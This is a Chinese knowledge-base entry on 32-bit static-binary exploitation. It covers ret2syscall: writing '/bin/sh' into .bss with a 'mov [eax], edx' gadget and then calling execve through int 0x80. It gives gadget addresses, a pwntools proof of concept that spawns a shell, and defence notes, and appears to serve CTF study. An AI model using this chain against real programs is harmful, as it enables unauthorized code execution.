---
id: binary-pwn-stack-ret2syscall-32bit-mov-write-bss-binsh
title: 32 位静态链接无 system 无 /bin/sh：ret2syscall 前用 mov dword ptr [eax], edx 把 /bin/sh 写进 .bss 再 int 0x80
type: scenario
domain: binary
path: binary/pwn/stack
technique: i386-ret2syscall-mov-write-bss-binsh
tags:
- pwn
- stack
- rop
- ret2syscall
- int-0x80
- execve
- i386
- static
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:45+08:00'
  notes: 已对照原文文字核对：静态链接 NX、无 system 无 /bin/sh；gadget int 0x80=0x080493e1、pop eax=0x080bae06、pop edx=0x0806e82a、pop edx/ecx/ebx=0x0806e850、mov dword ptr [eax],edx=0x0807b301、.bss=0x080eaf80 均一致（完整 exp 在外链图中，未逐行比对）。
url: /docs/binary/pwn/stack/binary-pwn-stack-ret2syscall-32bit-mov-write-bss-binsh/
draft: false
kb_aliases:
- mov [eax], edx 写 bss 的 ret2syscall
- 静态链接 ret2syscall 自建 /bin/sh
- 无 binsh 字符串的 execve ROP
---

## 一句话结论

32 位静态链接程序开了 NX、既没有 `system` 也没有 `"/bin/sh"` 字符串时，可用 `pop eax; ret`、`pop edx; ret`、`pop edx; pop ecx; pop ebx; ret` 加一个写内存 gadget `mov dword ptr [eax], edx; ret`，先把 `"/bin/sh\0"` 分两次写进可写的 `.bss`，再布置 `eax=11、ebx=bss、ecx=edx=0` 执行 `int 0x80` 完成 `execve` 取 shell。

## 原理

- 静态链接把 libc 一起编入，符号多但往往没有 `system` 的可用包装或 `/bin/sh` 字符串；NX 开着时不能执行栈上 shellcode，只能 ROP。
- 32 位 Linux 系统调用用 `eax` 放调用号（`execve`=11）、`ebx`/`ecx`/`edx` 放参数、`int 0x80` 进入内核；`execve("/bin/sh", NULL, NULL)` 在 Linux 上允许 argv/envp 为 NULL。
- 构造一个“任意写 4 字节”原语：把目标地址放进 `eax`、值放进 `edx`，执行 `mov dword ptr [eax], edx; ret`，就把值写到任意可写地址。用它把 8 字节 `"/bin/sh\0"` 写到 `.bss` 上（例如 `0x080eaf80`），以此为 `ebx` 指向的路径字符串。
- 剩余就是标准 ret2syscall：`pop eax; ret` 设 11、`pop edx; pop ecx; pop ebx; ret` 依次填 edx=0、ecx=0、ebx=bss；`int 0x80`。
- 为什么不用 read/gets 链：有的程序栈溢出长度有限或输入函数受限，而 `mov [eax], edx` gadget 不需要再调输入函数，链条更短且不依赖 stdin 再读。

## 触发条件

- 32 位静态链接 ELF，存在可覆盖返回地址的栈溢出，NX 开启。
- 二进制中没有 `system`、也没有现成 `"/bin/sh"` 字符串。
- 二进制（或静态链接进来的 libc 代码）中存在 `pop eax; ret`、`pop edx; ret`、`pop edx; pop ecx; pop ebx; ret`、`int 0x80`，以及写内存 gadget `mov dword ptr [eax], edx; ret`。
- 有已知可写地址（`.bss`/`.data`）。

## 利用步骤

1. `checksec`：NX 开、静态链接；`ROPgadget` 搜出 `int 0x80`、`pop eax; ret`、`pop edx; ret`、`pop ecx/ebx`、`mov dword ptr [eax], edx; ret`（本例：`int 0x80`=0x080493e1、`pop eax`=0x080bae06、`pop edx`=0x0806e82a、`pop edx;pop ecx;pop ebx;ret`=0x0806e850、`mov [eax],edx`=0x0807b301，`.bss`=0x080eaf80）。
2. 用 `mov [eax], edx` 写 `"/bin/sh\0"`：`pop eax → bss`+`pop edx → "/bin"`+`mov [eax],edx`，再 `pop eax → bss+4`+`pop edx → "/sh\0"`+`mov [eax],edx`。
3. `pop eax; ret` 设 `eax=11`；`pop edx; pop ecx; pop ebx; ret` 填 `edx=0`、`ecx=0`、`ebx=bss`。
4. 以 `int 0x80` 地址收尾，返回即执行 `execve("/bin/sh", NULL, NULL)`。
5. `p.interactive()` 拿 shell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')

pop_eax          = 0x080bae06   # pop eax ; ret
pop_edx          = 0x0806e82a   # pop edx ; ret
pop_edx_ecx_ebx  = 0x0806e850   # pop edx ; pop ecx ; pop ebx ; ret
mov_eax_edx      = 0x0807b301   # mov dword ptr [eax], edx ; ret
int_0x80         = 0x080493e1
bss              = 0x080eaf80

payload  = b'A' * offset        # offset 由 pattern 求
payload += p32(pop_eax) + p32(bss) + p32(pop_edx) + p32(u32(b'/bin')) + p32(mov_eax_edx)
payload += p32(pop_eax) + p32(bss + 4) + p32(pop_edx) + p32(u32(b'/sh\x00')) + p32(mov_eax_edx)
payload += p32(pop_eax) + p32(11)
payload += p32(pop_edx_ecx_ebx) + p32(0) + p32(0) + p32(bss)
payload += p32(int_0x80)

p = process('./chall'); p.sendline(payload); p.interactive()
```

（exp 仅见分析截图；gadget 地址与 `.bss` 取自文中文字。）

## 变体与关联

- 变体：没有 `mov [eax],edx` gadget 时改调 `read(0, bss, 8)` / `gets(bss)` 把字符串写进 bss（[[binary-pwn-stack-ret2syscall-32bit]]）。
- 变体：64 位用 `pop rdi; pop rsi; pop rdx; pop rax; syscall` 的 ret2syscall（[[binary-pwn-stack-ret2syscall-64bit-bss-binsh-execve]]）。
- 关联：[[binary-pwn-stack-ret2syscall-32bit]]、[[binary-pwn-stack-return-check-global-syscall-args-execve]]、[[binary-pwn-stack-bss-pivot-write-gadget-chunked-orw]]。

## 检测与防御

- 防御：开启 PIE + ASLR + Canary；动态链接 libc 并用 Full RELRO；编译时保留 stack protector。
- 检测：静态审计中检索栈溢出点与 `mov [reg], reg; ret` 类写内存 gadget 的可达性；运行时监控 `int 0x80` 的 execve 调用与栈上返回地址被改写的崩溃。
